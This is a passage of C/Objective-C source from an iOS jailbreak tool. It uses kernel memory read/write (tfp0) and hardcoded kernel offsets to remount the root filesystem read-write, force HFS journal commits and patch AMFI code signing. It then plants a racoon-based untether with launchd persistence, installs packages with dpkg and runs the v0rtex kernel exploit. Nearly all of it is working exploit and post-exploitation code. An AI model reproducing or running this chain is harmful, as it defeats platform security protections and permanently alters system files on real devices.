    uint32_t devvp, rdev, major, minor, dopen, slot;
    uint32_t flags, bopen, blevel, media, media_writable, media_level;
};

static int dev_open_state(mach_port_t tp, uint32_t hfsmp, uint32_t ks,
                          struct tf_dev_open *s)
{
    uint32_t spec = 0, minors = 0, buckets = 0, bucket = 0;
    memset(s, 0, sizeof *s);
    if (kvread32(tp, hfsmp + 0x34, &s->devvp) != 0 || s->devvp < 0x80000000u)
        return -1;
    if (kvread32(tp, s->devvp + 0x4c, &spec) != 0 || spec < 0x80000000u)
        return -2;
    if (kvread32(tp, spec + 0x0c, &s->rdev) != 0) return -3;
    s->major = s->rdev >> 24;
    s->minor = s->rdev & 0xffffffu;
    if (kvread32(tp, ks + 0x803fc5acu + s->major * 0x1cu, &s->dopen) != 0)
        return -4;
    if (kvread32(tp, ks + 0x80587dc0u + 0x04, &minors) != 0 ||
        minors < 0x80000000u || kvread32(tp, minors, &buckets) != 0 ||
        buckets < 0x80000000u ||
        kvread32(tp, buckets + 4u * (s->minor >> 6), &bucket) != 0 ||
        bucket < 0x80000000u)
        return -5;
    s->slot = bucket + 0x38u * (s->minor & 0x3fu);
    kvread32(tp, s->slot + 0x00, &s->flags);
    kvread32(tp, s->slot + 0x20, &s->bopen);
    kvread32(tp, s->slot + 0x24, &s->blevel);
    kvread32(tp, s->slot + 0x0c, &s->media);
    if (s->media >= 0x80000000u) {
        uint32_t v = 0;
        kvread32(tp, s->media + 0x5c, &v);
        s->media_writable = (v >> 8) & 0xffu;
        kvread32(tp, s->media + 0x70, &s->media_level);
    }
    return 0;
}

static void dev_open_log(mach_port_t tp, uint32_t hfsmp, uint32_t ks,
                         const char *tag)
{
    char l[300];
    struct tf_dev_open s;
    int r = dev_open_state(tp, hfsmp, ks, &s);
    snprintf(l, sizeof l,
             "dev %s: state=%d devvp=0x%x rdev=0x%x maj=%u min=0x%x dopen=0x%x slot=0x%x flags=0x%x bopen=%u blevel=0x%x writer=%u media=0x%x mw=%u mlevel=0x%x",
             tag, r, s.devvp, s.rdev, s.major, s.minor, s.dopen, s.slot,
             s.flags, s.bopen, s.blevel, !!(s.blevel & 2u), s.media,
             s.media_writable, s.media_level);
    tf_mlog(l);
}

static void vh_disk_log(const char *tag)
{
    unsigned char vh[512];
    char l[240];
    memset(vh, 0, sizeof vh);
    errno = 0;
    int fd = open("/dev/disk0s1s1", O_RDONLY);
    if (fd < 0) {
        snprintf(l, sizeof l, "vh %s: open errno=%d", tag, errno);
        tf_mlog(l);
        return;
    }
    errno = 0;
    ssize_t r = pread(fd, vh, 512, 1024);
    int e = errno;
    unsigned char v0[16];
    memset(v0, 0, sizeof v0);
    errno = 0;
    ssize_t r0 = pread(fd, v0, 16, 0);
    int e0 = errno;
    close(fd);
    uint32_t atrb = ((uint32_t)vh[4] << 24) | ((uint32_t)vh[5] << 16) |
                    ((uint32_t)vh[6] << 8) | (uint32_t)vh[7];
    snprintf(l, sizeof l,
             "vh %s: r=%d e=%d b=%02x%02x%02x%02x%02x%02x%02x%02x sig=%02x%02x atrb=0x%08x",
             tag, (int)r, e, vh[0], vh[1], vh[2], vh[3], vh[4], vh[5], vh[6], vh[7],
             vh[0], vh[1], atrb);
    tf_mlog(l);
    snprintf(l, sizeof l, "vh %s@0: r=%d e=%d b=%02x%02x%02x%02x%02x%02x%02x%02x",
             tag, (int)r0, e0, v0[0], v0[1], v0[2], v0[3], v0[4], v0[5], v0[6], v0[7]);
    tf_mlog(l);
}

#define TF_MAX_DEBS 5
#define TF_JOURNAL_INVALID 0x00020000u
#define TF_JOURNAL_BAD_FLAGS 0x00070000u

struct tf_stage {
    char stage0[640];
    char procyon[640];
    char debs[TF_MAX_DEBS][640];
    int ndebs;
};

struct tf_journal_state {
    uint32_t J, flags, aborted, flushing, async_io, writing_header;
    uint32_t header_failed, header, cur_tr, active_tr, last_error;
    uint32_t magic, start, end, sequence;
};

static const char *tf_deb_names[TF_MAX_DEBS] = {
    "apt7-lib_0.7.25.3-14_iphoneos-arm.deb",
    "apt7-key_0.7.25.3-3_iphoneos-arm.deb",
    "berkeleydb_4.6.21-5_iphoneos-arm.deb",
    "apt7_0.7.25.3-9_iphoneos-arm.deb",
    "com.breakfast.app_1.1.0_iphoneos-arm.deb",
};

static int tf_deb_index(const char *name)
{
    for (int i = 0; i < TF_MAX_DEBS; i++)
        if (strcmp(name, tf_deb_names[i]) == 0) return i;
    return -1;
}

static const char *tf_stage_name(int i)
{
    if (i == 0) return STAGE0_NAME;
    if (i == 1) return PROCYON_NAME;
    return tf_deb_names[i - 2];
}

static char *tf_stage_path(struct tf_stage *st, int i)
{
    if (i == 0) return st->stage0;
    if (i == 1) return st->procyon;
    return st->debs[i - 2];
}

static int tf_stage_payload(const char *dir, struct tf_stage *st)
{
    uint32_t mask = 0;
    size_t off = 0;
    memset(st, 0, sizeof *st);

    /* AFC exposes /var/mobile/Media.  Prefer each complete, verified file
       there and leave its path in tf_stage so extraction and dpkg consume it
       directly.  An existing but corrupt/unreadable file is a hard failure;
       the blob is only a fallback when that particular file is absent. */
    for (int i = 0; i < TF_MAX_DEBS + 2; i++) {
        const char *name = tf_stage_name(i);
        const char *sha = sha_for(name, strlen(name));
        char media[640], line[300];
        struct stat sb;
        snprintf(media, sizeof media, "/var/mobile/Media/%s", name);
        errno = 0;
        if (lstat(media, &sb) == 0) {
            off_t bytes = 0;
            int ok = sha256_file_ok(media, sha, &bytes);
            if (ok < 0) {
                snprintf(line, sizeof line,
                         "stage source=media name=%s read-failed code=%d", name, ok);
                tf_mlog(line);
                return ok;
            }
            if (!ok) {
                snprintf(line, sizeof line,
                         "stage source=media name=%s sha256=mismatch", name);
                tf_mlog(line);
                errno = EIO;
                return -4;
            }
            snprintf(tf_stage_path(st, i), 640, "%s", media);
            mask |= 1u << i;
            snprintf(line, sizeof line,
                     "stage source=media name=%s bytes=%lld sha256=ok",
                     name, (long long)bytes);
            tf_mlog(line);
        } else if (errno != ENOENT) {
            int e = errno;
            snprintf(line, sizeof line,
                     "stage source=media name=%s stat-failed errno=%d", name, e);
            tf_mlog(line);
            errno = e;
            return -errno;
        } else {
            snprintf(line, sizeof line, "stage media-missing name=%s; trying blob", name);
            tf_mlog(line);
        }
    }

    uint32_t complete = (1u << (TF_MAX_DEBS + 2)) - 1u;
    if (mask == complete) {
        st->ndebs = TF_MAX_DEBS;
        return 0;
    }

    /* A tiny blob containing only an unrelated pad.bin is valid here.  It is
       ignored, and matters only if one of the required Media files is absent. */
    if (!g_data || g_len < 8) { errno = ENOENT; return -5; }
    while (off + 4 <= g_len) {
        uint32_t nl = le32(g_data + off); off += 4;
        if (!nl || nl > 200 || off + nl + 4 > g_len) { errno = EINVAL; return -2; }
        char name[201];
        memcpy(name, g_data + off, nl); name[nl] = 0; off += nl;
        uint32_t dl = le32(g_data + off); off += 4;
        if (off + dl > g_len) { errno = EINVAL; return -3; }
        const unsigned char *body = g_data + off; off += dl;

        char *dst = NULL;
        uint32_t bit = 0;
        if (strcmp(name, STAGE0_NAME) == 0) { dst = st->stage0; bit = 1u; }
        else if (strcmp(name, PROCYON_NAME) == 0) { dst = st->procyon; bit = 2u; }
        else {
            int di = tf_deb_index(name);
            if (di >= 0) { dst = st->debs[di]; bit = 1u << (di + 2); }
        }
        if (!dst || (mask & bit)) continue; /* unknown/pad or Media already won */
        const char *sha = sha_for(name, nl);
        if (!sha || !sha256_ok(body, dl, sha)) {
            char line[300];
            snprintf(line, sizeof line,
                     "stage source=blob name=%s sha256=mismatch", name);
            tf_mlog(line);
            errno = EIO;
            return -4;
        }
        snprintf(dst, 640, "%s/%s", dir, name);
        int wr = write_all(dst, body, dl);
        if (wr != 0) return wr;
        mask |= bit;
        char line[300];
        snprintf(line, sizeof line,
                 "stage source=blob name=%s bytes=%u sha256=ok", name, dl);
        tf_mlog(line);
    }
    if (mask != complete) {
        for (int i = 0; i < TF_MAX_DEBS + 2; i++) {
            if (!(mask & (1u << i))) {
                char line[300];
                snprintf(line, sizeof line, "stage required-missing name=%s", tf_stage_name(i));
                tf_mlog(line);
            }
        }
        errno = ENOENT;
        return -5;
    }
    st->ndebs = TF_MAX_DEBS;
    return 0;
}

static int tf_mount_upgrade(mach_port_t tp, uint32_t kb, uint32_t mp,
                            uint32_t *hfsmp_out)
{
    char l[220];
    uint32_t mf0 = 0, mk0 = 0, mf1 = 0, mk1 = 0, hfsmp = 0, hf = 0;
    if (!mp || kvread32(tp, mp + 0x38, &mf0) != 0 ||
        kvread32(tp, mp + 0x3c, &mk0) != 0) return -1;
    if (patch_mount(tp, kb) != 0) return -2;

    if (mf0 & MNT_RDONLY) {
        /* Keep MNT_RDONLY and MNT_ROOTFS intact.  mount_common must observe
           RDONLY so it sets MNTK_WANTRDWR and executes d_open(FREAD|FWRITE),
           while HFS needs ROOTFS to accept an inconsistent boot volume.  The
           one temporary change removes only the independent typename-update
           prohibition; stale WANTRDWR is cleared before mount_common owns it. */
        if (kvwrite32(tp, mp + 0x3c, mk0 & ~(0x800u | 0x04000000u)) != 0) return -3;
        static char dev[] = "/dev/disk0s1s1";
        static char args[0x1000];
        memset(args, 0, sizeof args);
        *(char **)args = dev;
        errno = 0;
        int mr = mount("hfs", "/", MNT_UPDATE, args);
        int me = errno;
        if (mk0 & 0x800u) {
            uint32_t now = 0;
            if (kvread32(tp, mp + 0x3c, &now) == 0)
                kvwrite32(tp, mp + 0x3c, now | 0x800u);
        }
        snprintf(l, sizeof l, "mount: rc=%d errno=%d mf0=0x%08x mk0=0x%08x",
                 mr, me, mf0, mk0);
        tf_mlog(l);
        if (mr != 0) return -me;
    }

    kvread32(tp, mp + 0x38, &mf1);
    kvread32(tp, mp + 0x3c, &mk1);
    kvread32(tp, mp + 0x8b4, &hfsmp);
    if (hfsmp >= 0x80000000u) kvread32(tp, hfsmp, &hf);
    snprintf(l, sizeof l, "mount: post mf=0x%08x mk=0x%08x hfsmp=0x%x hf=0x%08x",
             mf1, mk1, hfsmp, hf);
    tf_mlog(l);
    if ((mf1 & MNT_RDONLY) || hfsmp < 0x80000000u || (hf & 1u)) return -6;
    *hfsmp_out = hfsmp;
    return 0;
}

static int tf_ensure_writer(mach_port_t tp, uint32_t hfsmp, uint32_t ks)
{
    char l[220];
    struct tf_dev_open s;
    /* The device-open probe is advisory: its offsets are unexercised, and a
       wrong read must never abort the run - the canary below is the real
       gate.  Only the returned state decides whether the fallback open is
       attempted, and even its failure is left to the canary to judge. */
    int sr = dev_open_state(tp, hfsmp, ks, &s);
    dev_open_log(tp, hfsmp, ks, "after-mount");
    if (sr != 0) {
        tf_mlog("writer: probe failed (advisory; continuing)");
        return 0;
    }
    if (s.bopen && (s.blevel & 2u)) return 0;
    if (s.devvp < 0x80000000u || s.dopen < 0x80000000u) {
        tf_mlog("writer: devvp/dopen unreadable (advisory; continuing)");
        return 0;
    }

    uint32_t get = kx_call((ks + 0x800fe440u) | 1u, s.devvp, 0, 0, 0, 0, 0, 0);
    uint32_t dev = 0, proc = 0, op = 0xffffffffu, put = 0xffffffffu;
    if (get == 0) {
        dev = kx_call((ks + 0x80113fc4u) | 1u, s.devvp, 0, 0, 0, 0, 0, 0);
        proc = kx_call((ks + 0x802f3762u) | 1u, 0, 0, 0, 0, 0, 0, 0);
        op = kx_call(s.dopen, dev, FREAD | FWRITE, S_IFBLK, proc, 0, 0, 0);
        put = kx_call((ks + 0x800fbdfeu) | 1u, s.devvp, 0, 0, 0, 0, 0, 0);
    }
    snprintf(l, sizeof l, "writer: fallback get=%u dev=0x%x proc=0x%x open=%u put=%u",
             get, dev, proc, op, put);
    tf_mlog(l);
    if (get != 0 || op != 0) return 0;   /* advisory: the canary decides */
    sr = dev_open_state(tp, hfsmp, ks, &s);
    dev_open_log(tp, hfsmp, ks, "after-fallback");
    if (!(sr == 0 && s.bopen && (s.blevel & 2u)))
        tf_mlog("writer: still not writer after fallback (advisory)");
    return 0;
}

static int tf_read_journal(mach_port_t tp, uint32_t hfsmp,
                           struct tf_journal_state *s)
{
    memset(s, 0, sizeof *s);
    if (kvread32(tp, hfsmp + 0x3bc, &s->J) != 0 || s->J < 0x80000000u) return -1;
    kvread32(tp, s->J + 0x38, &s->flags);
    kvread32(tp, s->J + 0x40, &s->aborted);
    kvread32(tp, s->J + 0x44, &s->flushing);
    kvread32(tp, s->J + 0x48, &s->async_io);
    kvread32(tp, s->J + 0x4c, &s->writing_header);
    kvread32(tp, s->J + 0x50, &s->header_failed);
    kvread32(tp, s->J + 0x68, &s->header);
    kvread32(tp, s->J + 0x84, &s->cur_tr);
    kvread32(tp, s->J + 0x8c, &s->active_tr);
    kvread32(tp, s->J + 0x12c, &s->last_error);
    if (s->header >= 0x80000000u) {
        kvread32(tp, s->header + 0x00, &s->magic);
        kvread32(tp, s->header + 0x08, &s->start);
        kvread32(tp, s->header + 0x10, &s->end);
        kvread32(tp, s->header + 0x2c, &s->sequence);
    }
    return 0;
}

static int tf_journal_healthy(const struct tf_journal_state *s)
{
    return s->J >= 0x80000000u && s->magic == 0x4a4e4c78u &&
           !(s->flags & TF_JOURNAL_BAD_FLAGS) && !s->aborted &&
           !s->flushing && !s->async_io && !s->writing_header &&
           !s->header_failed && !s->last_error;
}

static void tf_journal_state_log(const char *phase, const char *when,
                                 const struct tf_journal_state *s)
{
    char l[300];
    snprintf(l, sizeof l,
             "journal %s %s: J=0x%x flags=0x%x abort=%u flushing=%u async=%u writing=%u whf=%u err=%u magic=0x%08x cur=0x%x active=0x%x start=0x%x end=0x%x seq=0x%x healthy=%d",
             phase, when, s->J, s->flags, s->aborted, s->flushing,
             s->async_io, s->writing_header, s->header_failed, s->last_error,
             s->magic, s->cur_tr, s->active_tr, s->start, s->end,
             s->sequence, tf_journal_healthy(s));
    tf_mlog(l);
}

static int tf_commit(mach_port_t tp, uint32_t hfsmp, uint32_t ks,
                     const char *phase, int flush_header)
{
    char l[300];
    struct tf_journal_state a, b;
    int rr = tf_read_journal(tp, hfsmp, &a);
    if (rr != 0) {
        snprintf(l, sizeof l, "journal %s pre-read failed=%d hfsmp=0x%x",
                 phase, rr, hfsmp);
        tf_mlog(l);
        return -1;
    }
    tf_journal_state_log(phase, "pre", &a);
    if (!tf_journal_healthy(&a)) return -1;
    uint32_t lk = kx_call((ks + 0x8118ec40u) | 1u, hfsmp, 1, 0, 0, 0, 0, 0);
    uint32_t fl1 = kx_call((ks + 0x81167368u) | 1u, a.J, 3, 0, 0, 0, 0, 0);
    uint32_t ul = kx_call((ks + 0x8118eb58u) | 1u, hfsmp, 0, 0, 0, 0, 0, 0);
    uint32_t vh = 0, fl2 = 0;
    if (flush_header && fl1 == 0) {
        vh = kx_call((ks + 0x811801c4u) | 1u, hfsmp, 1, 0, 0, 0, 0, 0);
        lk = kx_call((ks + 0x8118ec40u) | 1u, hfsmp, 1, 0, 0, 0, 0, 0);
        fl2 = kx_call((ks + 0x81167368u) | 1u, a.J, 3, 0, 0, 0, 0, 0);
        ul = kx_call((ks + 0x8118eb58u) | 1u, hfsmp, 0, 0, 0, 0, 0, 0);
    }
    /* Durability tail, decoded from hfs_flush in the kernelcache: option 5
       is journal_flush plus the device dirty-buffer flush (buf_flushdirtyblks
       on hfs_devvp) - the unmount-equivalent.  A normal reboot(4) skips
       sync(), so this is the only thing pushing the journal-area and
       volume-header buffers through the driver. */
    uint32_t fl5 = 0xffffffffu;
    if (fl1 == 0)
        fl5 = kx_call((ks + 0x8118f7ccu) | 1u, hfsmp, 5, 0, 0, 0, 0, 0);
    rr = tf_read_journal(tp, hfsmp, &b);
    if (rr != 0) {
        snprintf(l, sizeof l, "journal %s post-read failed=%d", phase, rr);
        tf_mlog(l);
        return -4;
    }
    tf_journal_state_log(phase, "post", &b);
    snprintf(l, sizeof l,
             "commit %s: lock=%u flush=%u vh=%u flush2=%u unlock=%u full=%u flags=0x%x abort=%u whf=%u err=%u cur=0x%x active=0x%x start=0x%x end=0x%x seq=0x%x",
             phase, lk, fl1, vh, fl2, ul, fl5, b.flags, b.aborted, b.header_failed,
             b.last_error, b.cur_tr, b.active_tr, b.start, b.end, b.sequence);
    tf_mlog(l);
    /* hfs_lock_global/hfs_unlock_global are void; their observed r0 values are
       diagnostic only.  The journal and volume-header routines return status. */
    if (fl1 != 0 || (flush_header && (vh != 0 || fl2 != 0 || fl5 != 0))) return -2;
    return tf_journal_healthy(&b) ? 0 : -3;
}

static int tf_write_file(const char *path, const void *buf, size_t len, mode_t mode)
{
    int fd = open(path, O_CREAT | O_WRONLY | O_TRUNC, mode);
    if (fd < 0) return -errno;
    tf_put(fd, buf, len);
    off_t n = lseek(fd, 0, SEEK_END);
    if (n != (off_t)len) { close(fd); return -EIO; }
    if (fchmod(fd, mode) != 0 || fsync(fd) != 0) { int e = -errno; close(fd); return e; }
    if (close(fd) != 0) return -errno;
    return 0;
}

static int tf_link_is(const char *path, const char *want)
{
    char b[256];
    ssize_t n = readlink(path, b, sizeof b - 1);
    if (n <= 0) return 0;
    b[n] = 0;
    return strcmp(b, want) == 0;
}

static int tf_validate_procyon_data(void)
{
    return access("/var/root/procyon/stage1/part1.conf", R_OK) == 0 &&
           access("/var/root/procyon/stage2", X_OK) == 0 &&
           access("/var/root/procyon/stage3.bin", X_OK) == 0 &&
           access("/var/root/procyon/backup/wifiFirmwareLoaderLegacy", X_OK) == 0 &&
           access("/var/root/procyon/backup/backboardd", X_OK) == 0 &&
           access("/var/root/procyon/backup/racoon.conf", R_OK) == 0;
}

static int tf_validate_procyon_links(void)
{
    return tf_link_is("/usr/libexec/wifiFirmwareLoaderLegacy", "/usr/sbin/racoon") &&
           tf_link_is("/etc/racoon/racoon.conf", "/var/root/procyon/stage1/part1.conf");
}

static int tf_validate_procyon(void)
{
    return tf_validate_procyon_data() && tf_validate_procyon_links();
}

static void tf_extract_log(const char *phase, int rc, int errors_before,
                           int fsync_before)
{
    char l[180];
    snprintf(l, sizeof l, "extract %s: rc=%d errors=%d fsync_errors=%d",
             phase, rc, g_untar_errors - errors_before,
             g_untar_fsync_errors - fsync_before);
    tf_mlog(l);
}

static int tf_fail(int code, const char *phase)
{
    char l[180];
    snprintf(l, sizeof l, "ABORT phase=%s code=%d errno=%d (no reboot)", phase, code, errno);
    tf_mlog(l);
    return code;
}

__attribute__((visibility("default")))
int tessera_run(unsigned char *data, unsigned len)
{
    tf_mlog("phase entry: begin");
    g_data = data; g_len = len;
    uint32_t kb = 0, mp = 0, hfsmp = 0;
    mach_port_t tp = tf_root(&kb, &mp);
    if (tp == MACH_PORT_NULL) return tf_fail(-1, "root-tfp0");
    if (!mp) return tf_fail(-2, "root-mount");
    if (getuid() != 0 || geteuid() != 0) return tf_fail(-3, "root-credentials");
    tf_mlog("phase root: tfp0, kernel credentials, and root mount verified");

    const char *tmp = getenv("TMPDIR");
    if (!tmp) tmp = "/tmp/";
    char dir[512];
    snprintf(dir, sizeof dir, "%stessera", tmp);
    if (mkdir(dir, 0755) != 0 && errno != EEXIST) return tf_fail(-2, "stage-mkdir");
    struct tf_stage st;
    int r = tf_stage_payload(dir, &st);
    if (r != 0) return tf_fail(r, "stage-payload");
    tf_mlog("phase stage: all payload files verified");

    r = tf_mount_upgrade(tp, kb, mp, &hfsmp);
    if (r != 0) return tf_fail(r, "mount-upgrade");
    uint32_t sig = 0, J = 0;
    kvread32(tp, hfsmp + 0xb0, &sig);
    kvread32(tp, hfsmp + 0x3bc, &J);
    {
        char l[180];
        snprintf(l, sizeof l, "hfs validate: hfsmp=0x%x sig=0x%04x journal=0x%x",
                 hfsmp, sig & 0xffffu, J);
        tf_mlog(l);
    }
    if ((sig & 0xffffu) != 0x482bu || J < 0x80000000u)
        return tf_fail(-7, "hfs-validate");

    r = kx_init(tp, kb);
    if (r != 0) return tf_fail(r, "kexec");
    uint32_t ks = kslide_of(kb);
    r = tf_ensure_writer(tp, hfsmp, ks);
    if (r != 0) { kx_term(); return tf_fail(r, "writer-open"); }
    tf_mlog("phase mount: rw with writer open");

    /* Report 152's open question, answered in one landing: do journal-area
       and device reads (blockmap + strategy) work at all after the upgrade?
       Read-only probes; the canary below still gates all heavy work. */
    if (shim_init(tp, kb) != 0)
        tf_mlog("shim: unavailable; probes skipped (canary still gates)");
    if (g_shim_ok)
        tf_probe_journal(tp, ks, hfsmp, mp, "pre-canary");

    /* The canary is the gate for all heavy rootfs work.  It must create a
       fresh catalog transaction, fsync its data, commit the journal with wait
       and full-cache-flush, persist the dirty volume header, and leave no
       invalid/abort/error state. */
    unlink("/usr/.tessera-canary");
    r = tf_write_file("/usr/.tessera-canary", "tessera-canary\n", 15, 0644);
    {
        char l[120];
        snprintf(l, sizeof l, "canary write: rc=%d errno=%d", r, errno);
        tf_mlog(l);
    }
    if (r == 0) r = tf_commit(tp, hfsmp, ks, "canary", 1);
    if (r != 0) { kx_term(); return tf_fail(r, "canary"); }
    tf_mlog("phase canary: committed healthy");

    int ue0 = g_untar_errors, uf0 = g_untar_fsync_errors;
    g_untar_skip_danger = 1;
    g_untar_skip_boot_links = 1;
    r = extract_tgz(st.procyon, "/");
    g_untar_skip_danger = 0;
    g_untar_skip_boot_links = 0;
    tf_extract_log("procyon-data", r, ue0, uf0);
    if (r != 0 || g_untar_errors != ue0 || g_untar_fsync_errors != uf0 ||
        !tf_validate_procyon_data()) {
        kx_term(); return tf_fail(-20, "procyon-data");
    }
    r = tf_commit(tp, hfsmp, ks, "procyon-data", 0);
    if (r != 0) { kx_term(); return tf_fail(r, "procyon-data-commit"); }
    tf_mlog("phase procyon-data: backing files committed; boot links untouched");

    /* Only now replace the two boot-facing links.  A failure before this
       point leaves the stock Wi-Fi firmware loader in place. */
    ue0 = g_untar_errors; uf0 = g_untar_fsync_errors;
    g_untar_only_boot_links = 1;
    r = extract_tgz(st.procyon, "/");
    g_untar_only_boot_links = 0;
    tf_extract_log("procyon-links", r, ue0, uf0);
    if (r != 0 || g_untar_errors != ue0 || g_untar_fsync_errors != uf0 ||
        !tf_validate_procyon()) {
        kx_term(); return tf_fail(-21, "procyon-links");
    }
    r = tf_commit(tp, hfsmp, ks, "procyon-links", 0);
    if (r != 0) { kx_term(); return tf_fail(r, "procyon-links-commit"); }
    tf_mlog("phase procyon-links: untether boot links committed");

    ue0 = g_untar_errors; uf0 = g_untar_fsync_errors;
    r = extract_tgz(st.stage0, "/");
    tf_extract_log("bootstrap", r, ue0, uf0);
    if (r != 0 || g_untar_errors != ue0 || g_untar_fsync_errors != uf0 ||
        access("/usr/bin/dpkg", X_OK) != 0) {
        kx_term(); return tf_fail(-22, "bootstrap");
    }
    r = tf_commit(tp, hfsmp, ks, "bootstrap", 0);
    if (r != 0) { kx_term(); return tf_fail(r, "bootstrap-commit"); }
    tf_mlog("phase bootstrap: committed");

    r = apply_amfi_patches(tp, kb);
    {
        char l[100];
        snprintf(l, sizeof l, "phase amfi: patch_errors=%d", r);
        tf_mlog(l);
    }
    if (r != 0) { kx_term(); return tf_fail(-23, "amfi"); }
    char *argv[TF_MAX_DEBS + 7];
    int ac = 0;
    argv[ac++] = "/usr/bin/dpkg";
    argv[ac++] = "-i";
    argv[ac++] = "--force-confdef";
    argv[ac++] = "--force-confold";
    argv[ac++] = "--force-depends";
    for (int i = 0; i < st.ndebs; i++) argv[ac++] = st.debs[i];
    argv[ac] = NULL;
    tf_mlog("phase dpkg: installing APT and Breakfast packages");
    r = run(argv, "/var/mobile/Media/tessera-install.log");
    {
        char l[100];
        snprintf(l, sizeof l, "phase dpkg: exit=%d", r);
        tf_mlog(l);
    }
    if (r != 0) { kx_term(); return tf_fail(r, "dpkg"); }
    mkdir("/etc/apt", 0755);
    mkdir("/etc/apt/sources.list.d", 0755);
    static const char repo[] = "deb http://apps.nnx.fyi/repo/ ./\n";
    r = tf_write_file("/etc/apt/sources.list.d/breakfast.list", repo, sizeof repo - 1, 0644);
    if (r != 0 || access("/usr/bin/apt-get", X_OK) != 0 ||
        access("/Applications/Breakfast.app/Breakfast", X_OK) != 0) {
        kx_term(); return tf_fail(-24, "packages");
    }
    r = tf_commit(tp, hfsmp, ks, "packages", 0);
    if (r != 0) { kx_term(); return tf_fail(r, "packages-commit"); }
    tf_mlog("phase packages: APT and Breakfast committed");

    /* Arm launchd only after every executable and package is in place. */
    ue0 = g_untar_errors; uf0 = g_untar_fsync_errors;
    g_untar_only_danger = 1;
    r = extract_tgz(st.procyon, "/");
    g_untar_only_danger = 0;
    tf_extract_log("activation-plist", r, ue0, uf0);
    struct stat ds;
    memset(&ds, 0, sizeof ds);
    if (r == 0) r = chown("/var/db/com.apple.xpc.launchd/disabled.plist", 0, 0);
    if (r == 0) r = chmod("/var/db/com.apple.xpc.launchd/disabled.plist", 0644);
    int dfd = open("/var/db/com.apple.xpc.launchd/disabled.plist", O_RDONLY);
    if (r == 0 && dfd >= 0) r = fsync(dfd);
    if (dfd >= 0) close(dfd);
    if (r != 0 || g_untar_errors != ue0 || g_untar_fsync_errors != uf0 ||
        stat("/var/db/com.apple.xpc.launchd/disabled.plist", &ds) != 0 || ds.st_uid != 0) {
        kx_term(); return tf_fail(-25, "activation-plist");
    }
    unlink("/usr/.tessera-canary");
    r = tf_commit(tp, hfsmp, ks, "activation", 1);
    if (r != 0) { kx_term(); return tf_fail(r, "activation-commit"); }
    tf_mlog("phase activation: launchd plist committed");

    if (!tf_validate_procyon() || access("/usr/bin/apt-get", X_OK) != 0 ||
        access("/Applications/Breakfast.app/Breakfast", X_OK) != 0)
        { kx_term(); return tf_fail(-26, "final-verify"); }
    vh_disk_log("complete");
    journal_log(tp, hfsmp, "complete");
    tf_mlog("phase complete: install durable; reboot RB_NOSYNC");
    kx_term();
    sleep(1);
    reboot(4);
    return tf_fail(-27, "reboot-returned");
}

/* Safe extraction diagnostic: skip ./var, log each failure, clean reboot */
/* Read-only verify: did the untether install and take over? */
/* sock_port feasibility: WebContent must be able to create an AF_INET6
   socket and set its IPv6 options.  No kernel exploit here. */
__attribute__((visibility("default")))
int tessera_socktest(void)
{
    errno = 0;
    int s = socket(AF_INET6, SOCK_STREAM, IPPROTO_TCP);
    int e1 = errno;
    NSLog(@"TESSERA-SOCKTEST socket=%d errno=%d", s, e1);
    if (s < 0) return 0x50;
    struct so_np_extensions sonpx;
    sonpx.npx_flags = SONPX_SETOPTSHUT;
    sonpx.npx_mask = SONPX_SETOPTSHUT;
    errno = 0;
    int r2 = setsockopt(s, SOL_SOCKET, SO_NP_EXTENSIONS, &sonpx, sizeof sonpx);
    int e2 = errno;
    int minmtu = -1;
    errno = 0;
    int r3 = setsockopt(s, IPPROTO_IPV6, 42 /* IPV6_USE_MIN_MTU */, &minmtu, sizeof minmtu);
    int e3 = errno;
    errno = 0;
    int r4 = disconnectx(s, 0, 0);
    int e4 = errno;
    NSLog(@"TESSERA-SOCKTEST np=%d/%d mtu=%d/%d disc=%d/%d", r2, e2, r3, e3, r4, e4);
    close(s);
    return 0x51;
}

__attribute__((visibility("default")))
int run_v0rtex_payload(unsigned char *data, unsigned len)
{
    g_data = data;
    g_len = len;
    offsets_t *off = get_offsets();
    if (!off) { NSLog(@"V0RTEX-NOOFF"); return -1; }
    NSLog(@"V0RTEX-START base=0x%x payload=%u ver=%s", (unsigned)off->base, len, off->version);
    NSLog(@"V0RTEX enter kbase=0x%x", (unsigned)off->base);
    kern_return_t kr = KERN_FAILURE;
    for (int attempt = 1; attempt <= 5; attempt++) {
        NSLog(@"V0RTEX attempt %d", attempt);
        kr = v0rtex(off, v0_cb, NULL);
        NSLog(@"V0RTEX attempt %d kr=%d", attempt, (int)kr);
        if (kr == KERN_SUCCESS) break;
        usleep(200000);
    }
    NSLog(@"V0RTEX-DONE kr=%d", (int)kr);
    return (int)kr;
}

/* Mapper self-test: exercises the relocated image, its binds and file I/O
   without touching the kernel.  Writes a marker in TMPDIR so the host can
   confirm the mapped dylib really ran. */
__attribute__((visibility("default")))
int tessera_map_test(void)
{
    const char *tmp = getenv("TMPDIR");
    if (!tmp) tmp = "/tmp/";
    char path[512];
    snprintf(path, sizeof path, "%stessera-map.log", tmp);
    char line[160];
    int n = snprintf(line, sizeof line, "MAP-ENTRY ok uid=%d euid=%d tmpdir=%s\n",
                     getuid(), geteuid(), tmp);
    int fd = open(path, O_CREAT | O_WRONLY | O_APPEND, 0644);
    if (fd >= 0) { (void)!write(fd, line, (size_t)n); close(fd); }
    NSLog(@"TESSERA-MAP-ENTRY ok uid=%d euid=%d n=%d fd=%d", getuid(), geteuid(), n, fd);
    return 0x5E55E4A;
}

/* Remount diagnostics, run through the JIT mapper. */
__attribute__((visibility("default")))
int tessera_remount_test(void)
{
    struct statfs fs;
    int r1 = statfs("/", &fs);
    int e1 = errno;
    NSLog(@"RM statfs r=%d errno=%d flags=0x%x type=%s dir=%s",
          r1, e1, fs.f_flags, fs.f_fstypename, fs.f_mntonname);

    struct statfs a;
    memcpy(&a, &fs, sizeof a);
    a.f_flags &= ~MNT_RDONLY;
    errno = 0;
    int r2 = mount(a.f_fstypename, a.f_mntonname, MNT_UPDATE, &a);
    int e2 = errno;
    NSLog(@"RM mount(type,dir) r=%d errno=%d", r2, e2);

    errno = 0;
    int r3 = mount("hfs", "/", MNT_UPDATE, &a);
    int e3 = errno;
    NSLog(@"RM mount(hfs,/) r=%d errno=%d", r3, e3);

    struct statfs b;
    if (statfs("/", &b) == 0)
        NSLog(@"RM after flags=0x%x ro=%d", b.f_flags, !!(b.f_flags & MNT_RDONLY));
    return 0x524d;
}

/* ---- Stage 2: the untether has patched AMFI, so unsigned exec works.
   Download the bootstrap natively, install it with dpkg, point APT at the
   Breakfast repo. ------------------------------------------------------- */

static int tf_download(const char *url, const char *path)
{
    @autoreleasepool {
        NSURL *u = [NSURL URLWithString:[NSString stringWithUTF8String:url]];
